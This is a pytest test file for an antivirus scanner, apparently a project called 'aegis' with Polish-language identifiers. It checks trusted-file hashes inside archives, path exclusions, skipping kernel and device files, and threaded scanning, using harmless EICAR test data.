def test_concurrent_scans_share_the_scanner_safely(db, config, samples) -> None:
    config.use_scan_cache = True
    config.scan_threads = 2
    scanner = Scanner(db, config)
    errors: list[BaseException] = []
    results: list[int] = []

    def worker() -> None:
        try:
            results.append(len(scanner.scan_paths([samples]).threats))
        except BaseException as exc:  # noqa: BLE001
            errors.append(exc)

    threads = [threading.Thread(target=worker) for _ in range(4)]
    for thread in threads:
        thread.start()
    for thread in threads:
        thread.join(60)
    assert not errors, errors
    assert results == [2, 2, 2, 2]


def test_heuristic_only_file_stays_below_quarantine_level(scanner: Scanner, tmp_path) -> None:
    """Heuristics alone must never reach CRITICAL - that is the fusion contract."""
    target = tmp_path / "faktura.pdf.exe"
    target.write_bytes(b"MZ" + b"\x00" * 400)
    verdict = scanner.scan_file(target)
    assert verdict.severity in (Severity.CLEAN, Severity.LOW, Severity.MEDIUM)
    assert all(d.score <= SCORE_HEURISTIC_STRONG for d in verdict.detections)


# --------------------------------------------------------------------------
# Files the user vouched for, and results nobody needs
# --------------------------------------------------------------------------
@pytest.mark.parametrize("cached", [False, True], ids=["bez-pamieci", "z-pamiecia"])
def test_a_file_the_user_vouched_for_is_left_alone(db, config, bus, samples, eicar_bytes, cached):
    config.use_scan_cache = cached
    scanner = Scanner(db, config, bus)
    target = samples / "eicar.com"
    assert scanner.scan_file(target).is_threat          # remembered as a threat, if at all
    config.trusted_files.append(hashlib.sha256(eicar_bytes).hexdigest())
    verdict = scanner.scan_file(target)
    assert verdict.trusted and not verdict.is_threat and verdict.detections == []

    # Trust is in the content.  Neither the name nor the place inherits it...
    target.write_bytes(eicar_bytes + b" ")
    assert not scanner.scan_file(target).trusted
    # ...and it can be withdrawn.
    target.write_bytes(eicar_bytes)
    config.trusted_files.clear()
    assert scanner.scan_file(target).is_threat


def tar(items: dict[str, bytes], mode: str = "w") -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode=mode) as archive:
        for name, payload in items.items():
            info = tarfile.TarInfo(name)
            info.size = len(payload)
            archive.addfile(info, io.BytesIO(payload))
    return buffer.getvalue()


def stored(items: dict[str, bytes]) -> bytes:
    """As zip does it with whatever does not get smaller: it can be seen from outside."""
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w") as archive:
        for name, payload in items.items():
            archive.writestr(name, payload)
    return buffer.getvalue()


BACKUPS = {
    "zip": make_zip, "zip-bez-kompresji": stored, "tar": tar, "tar.gz": lambda i: tar(i, "w:gz"),
    "gz": lambda items: gzip.compress(items["narzedzia/klucz.exe"]),
    "zip-w-zip": lambda items: stored({"kopia.zip": stored(items), "b.txt": b"nic"}),
    "tar-w-zip": lambda items: make_zip({"b.txt": b"nic", "kopia.tar": tar(items)}),
}


@pytest.mark.parametrize("cached", [False, True], ids=["bez-pamieci", "z-pamiecia"])
@pytest.mark.parametrize("kind", BACKUPS)
def test_a_backup_of_a_file_the_user_vouched_for(db, config, tmp_path, eicar_bytes, kind, cached):
    """It was put away every night, for every new archive has another checksum."""
    config.use_scan_cache = cached
    db.add(Indicator(IndicatorKind.PATTERN, eicar_bytes.hex(), "Wzorzec.Eicar"))
    known = eicar_bytes + b"\r\nnarzedzie " * 30
    target = tmp_path / "kopia-zapasowa"
    target.write_bytes(BACKUPS[kind]({"a.txt": b"notatki", "narzedzia/klucz.exe": known}))
    scanner = Scanner(db, config)
    assert scanner.scan_file(target).is_threat              # remembered as a threat, if at all
    config.trusted_files.append(hashlib.sha256(known).hexdigest())
    for _ in range(2):
        verdict = scanner.scan_file(target)
        assert verdict.detections == [] and verdict.incomplete is None and not verdict.trusted
        assert not scanner.scan_file(target, data=target.read_bytes()).is_threat, "tak pyta ochrona"
    config.trusted_files.clear()                                    # it can be withdrawn
    assert scanner.scan_file(target).is_threat


@pytest.mark.parametrize("kind", ["zip", "zip-bez-kompresji", "tar", "zip-w-zip"])
def test_trust_in_one_file_does_not_cover_what_is_packed_with_it(
    db, config, tmp_path, eicar_bytes, kind
) -> None:
    db.add(Indicator(IndicatorKind.PATTERN, eicar_bytes.hex(), "Wzorzec.Eicar"))
    known, target = eicar_bytes + b" znany" * 20, tmp_path / "paczka"
    config.trusted_files.append(hashlib.sha256(known).hexdigest())
    scanner = Scanner(db, config)
    vouched = {"narzedzia/klucz.exe": known}
    for name, more in (("nic", b"nic"), ("to samo inaczej", eicar_bytes), ("wiecej", known + b"!")):
        target.write_bytes(BACKUPS[kind]({**vouched, "b": more}))
        assert scanner.scan_file(target).is_threat is (name != "nic"), name
    # Nor what is in front of the archive, in the program that unpacks it.
    target.write_bytes(b"MZ" + bytes(99) + eicar_bytes + BACKUPS[kind](vouched))
    assert scanner.scan_file(target).is_threat


def test_a_big_backup_of_a_file_the_user_vouched_for(
    db, config, tmp_path, eicar_bytes, monkeypatch
) -> None:
    """It is read from the disk, and only its beginning is held in memory."""
    monkeypatch.setattr("aegis.core.scanner.ANALYSIS_LIMIT", 1000)
    db.add(Indicator(IndicatorKind.PATTERN, eicar_bytes.hex(), "Wzorzec.Eicar"))
    known, target = eicar_bytes + b" znany" * 20, tmp_path / "duzy.zip"
    config.trusted_files.append(hashlib.sha256(known).hexdigest())
    noise = os.urandom(3000)
    target.write_bytes(stored({"szum": noise, "klucz.exe": known}))
    assert Scanner(db, config).scan_file(target).detections == []
    target.write_bytes(stored({"szum": noise, "klucz.exe": known}) + eicar_bytes)
    assert Scanner(db, config).scan_file(target).is_threat


def test_clean_files_need_not_be_kept(scanner: Scanner, samples) -> None:
    """A whole system has a million of them; the counters still know."""
    for number in range(30):
        (samples / f"czysty{number}.txt").write_text("nic ciekawego " * 9)
    everything = scanner.scan_paths([samples])
    short = scanner.scan_paths([samples], keep_clean=False)
    assert len(everything.verdicts) == 33 and len(short.verdicts) == 2
    assert {v.path for v in short.verdicts} == {v.path for v in everything.threats}
    assert short.stats.files_scanned == everything.stats.files_scanned == 33


def test_what_could_not_be_checked_is_always_kept(
    scanner: Scanner, samples, config, monkeypatch
) -> None:
    """Links and exclusions get a mention while there are few; these always do."""
    monkeypatch.setattr("aegis.core.scanner._KEEP_SKIPPED", 0)
    config.max_file_size = 1000
    (samples / "wielki.bin").write_bytes(b"\x00" * 5000)
    (samples / "uszkodzony.zip").write_bytes(b"PK\x03\x04" + b"\x00" * 60)
    kept = {os.path.basename(v.path) for v in scanner.scan_paths([samples], keep_clean=False).verdicts}
    assert {"wielki.bin", "uszkodzony.zip"} <= kept


def test_events_tell_a_scan_from_a_file_checked_in_passing(scanner: Scanner, samples, bus) -> None:
    """Otherwise realtime protection would move the progress bar of a scan."""
    from aegis.events import EventType

    scanner.scan_file(samples / "eicar.com")
    passing = bus.history(types={EventType.SCAN_FILE_DONE, EventType.THREAT_FOUND})
    assert passing and all(event.payload["job"] is False for event in passing)
    scanner.scan_paths([samples])
    asked_for = bus.history(types={EventType.SCAN_FILE_DONE, EventType.THREAT_FOUND})[len(passing):]
    assert asked_for and all(event.payload["job"] is True for event in asked_for)


# --------------------------------------------------------------------------
# What not to look at
# --------------------------------------------------------------------------
def test_exclusions_in_the_settings(config, monkeypatch, tmp_path) -> None:
    monkeypatch.setenv("HOME", str(tmp_path))
    monkeypatch.setenv("USERPROFILE", str(tmp_path))
    config.excluded_names = ["node_modules", "/proc"]
    config.excluded_paths = ["~/archiwum", str(tmp_path / "jeden.iso")]
    root = str(tmp_path / "projekty")
    for path, expected in {
        f"{root}/node_modules": True, f"{root}/a/node_modules/b/c.js": True,
        f"{root}/moje_node_modules/x": False, f"{root}/a.txt": False,
        str(tmp_path / "archiwum" / "stare" / "x.zip"): True, str(tmp_path / "archiwum2"): False,
        str(tmp_path / "jeden.iso"): True, "/proc/1/maps": True, "/processed/x": False,
    }.items():
        assert config.is_excluded(path, below=root) is expected, path
    # What lies above the folder somebody chose is none of our business.
    inside = f"{root}/node_modules/pakiet"
    assert not config.is_excluded(f"{inside}/index.js", below=inside)


def test_a_folder_asked_for_by_name_is_scanned(scanner: Scanner, tmp_path, eicar_bytes) -> None:
    """``aegis scan ./venv`` said "no files" and called it a day."""
    folder = tmp_path / "venv" / "lib"
    folder.mkdir(parents=True)
    (folder / "e.com").write_bytes(eicar_bytes)
    scanner.config.excluded_names = ["venv"]
    assert len(scanner.scan_paths([tmp_path / "venv"]).threats) == 1
    assert len(scanner.scan_paths([folder]).threats) == 1
    (passed_over,) = scanner.scan_paths([tmp_path]).verdicts
    assert (passed_over.path, passed_over.skipped) == (
        str(tmp_path / "venv"), "folder wykluczony ze skanowania"
    )


@pytest.fixture()
def in_dev_shm(eicar_bytes):
    """A folder with a threat in it, in a place of the system that anybody may write to."""
    if not os.access("/dev/shm", os.W_OK):
        pytest.skip("brak /dev/shm")
    folder = tempfile.mkdtemp(dir="/dev/shm", prefix="aegis-test-")
    with open(os.path.join(folder, "e.com"), "wb") as fh:
        fh.write(eicar_bytes)
    yield folder
    shutil.rmtree(folder)


def test_a_place_named_explicitly_is_scanned_wherever_it_lies(scanner: Scanner, in_dev_shm) -> None:
    """``aegis scan /run/media/ja/PENDRIVE`` said nothing, and that all was well."""
    for named in (in_dev_shm, os.path.join(in_dev_shm, "e.com")):
        assert len(scanner.scan_paths([named]).threats) == 1
    # Unless the user has said so.
    scanner.config.excluded_paths = ["/dev/shm"]
    result = scanner.scan_paths([in_dev_shm])
    assert [v.skipped for v in result.verdicts] == ["wykluczony ze skanowania"]
    assert (result.stats.files_scanned, result.stats.files_skipped) == (0, 1)


def test_places_of_the_system_and_what_is_plugged_in(config) -> None:
    config.excluded_names += ["/opt/cudze", ".git"]
    for path, start, expected in (
        ("/run/lock", "/", True), ("/dev/sda", "/", True), ("/snap/x", "/", True),
        ("/run/user/1000/a", "/run/user/1000", False), ("/dev/shm/a", "/dev/shm", False),
        ("/run/media", "/", False), ("/run/media/ja/PENDRIVE/a.exe", "/", False),
        ("/run/media/ja/PENDRIVE/a.exe", "", False), ("/run/mediana", "/", True),
        ("/run/media/ja/PENDRIVE/.git", "/run/media/ja/PENDRIVE", True),
        ("/opt/cudze/a", "/", True), ("/opt/cudze/a", "/opt/cudze", True),
        ("/proc", "/", True), ("/sys/kernel", "/", True),
    ):
        assert config.is_excluded(path, below=start) is expected, (path, start)
    for own in ("/run", "/run/media/ja"):
        config.excluded_paths = [own]
        assert config.is_excluded("/run/media/ja/a", below="/run/media/ja/a"), own
    # They used to be listed one by one, and somebody may have taken one off the list.
    config.excluded_paths, config.excluded_names = [], ["/proc", "/sys", "/dev", "/run"]
    assert config.is_excluded("/dev/sda", below="/") and not config.is_excluded("/snap/x", below="/")


def test_a_scan_of_everything_includes_what_is_plugged_in(
    scanner: Scanner, tmp_path, eicar_bytes, monkeypatch
) -> None:
    run = tmp_path / "run"
    (run / "media" / "ja" / "PENDRIVE").mkdir(parents=True)
    (run / "media" / "ja" / "PENDRIVE" / "e.com").write_bytes(eicar_bytes)
    (run / "inne.com").write_bytes(eicar_bytes)
    monkeypatch.setattr("aegis.config.SYSTEM_PLACES", (str(run),), raising=False)
    monkeypatch.setattr("aegis.config.MOUNT_POINTS", (str(run / "media"),), raising=False)
    result = scanner.scan_paths([tmp_path])
    assert [v.path for v in result.threats] == [str(run / "media" / "ja" / "PENDRIVE" / "e.com")]
    assert result.left_out == [], "o tym mówi dokumentacja, nie każdy wynik"
    scanner.config.excluded_paths = [str(run)]
    assert scanner.scan_paths([tmp_path]).threats == []


@pytest.mark.parametrize("threads", [1, 4])
def test_a_folder_that_cannot_be_opened_is_reported(
    scanner: Scanner, samples, monkeypatch, threads
) -> None:
    """A cron job took it for clean."""
    scanner.config.scan_threads = threads
    shut, scandir = str(samples / "sub"), os.scandir

    def refusing(path="."):
        if os.fspath(path) == shut or str(path) == shut:
            raise PermissionError(13, "Permission denied")
        return scandir(path)

    monkeypatch.setattr(os, "scandir", refusing)
    for start, scanned in ((samples, 1), (shut, 0)):
        result = scanner.scan_paths([start], keep_clean=False)
        assert (result.stats.files_scanned, result.stats.errors) == (scanned, 1)
        (verdict,) = [v for v in result.verdicts if v.error]
        assert verdict.path == shut and "katalogu" in verdict.error
        assert not verdict.was_checked and not verdict.is_threat


linux_only = pytest.mark.skipif(not os.path.ismount("/proc"), reason="wymaga /proc")


@linux_only
def test_what_the_kernel_shows_is_not_read(scanner: Scanner, tmp_path, monkeypatch) -> None:
    """Some of it never ends.  Whoever asks for it is told so."""
    opened: list[str] = []
    real = open
    monkeypatch.setattr("builtins.open", lambda path, *a, **k: opened.append(str(path)) or real(path, *a, **k))
    for named in ("/proc", "/proc/self/maps", "/proc/sys/kernel", "/sys", "/sys/kernel"):
        result = scanner.scan_paths([named])
        assert (result.stats.files_scanned, result.stats.errors) == (0, 1), named
        assert [v.path for v in result.verdicts] == [named]
        assert "jądr" in result.verdicts[0].error
    # Come across on the way, under whatever name, it is passed over.
    (tmp_path / "chroot").mkdir()
    (tmp_path / "chroot" / "proc").symlink_to("/proc")
    scanner.config.follow_symlinks = True
    assert scanner.scan_paths([tmp_path / "chroot"]).stats.files_scanned == 0
    assert not [
        path for path in opened
        if path.startswith(("/proc", "/sys", str(tmp_path))) and path != "/proc/self/mountinfo"
    ]


@linux_only
def test_a_container_can_be_scanned_from_outside(scanner: Scanner, samples) -> None:
    """``/proc/PID/root`` leads out of /proc again, to the files another process sees."""
    assert len(scanner.scan_paths([f"/proc/self/root{samples}"]).threats) == 2


@linux_only
def test_a_device_is_not_read(scanner: Scanner, tmp_path) -> None:
    result = scanner.scan_paths(["/dev/zero"])
    assert (result.stats.files_scanned, result.stats.errors) == (0, 1)
    assert "urządzenie" in result.verdicts[0].error
    os.mkfifo(tmp_path / "potok")                    # nobody will ever write to it
    assert scanner.scan_paths([tmp_path / "potok"]).stats.files_skipped == 1
    assert scanner.scan_paths([tmp_path]).stats.errors == 0
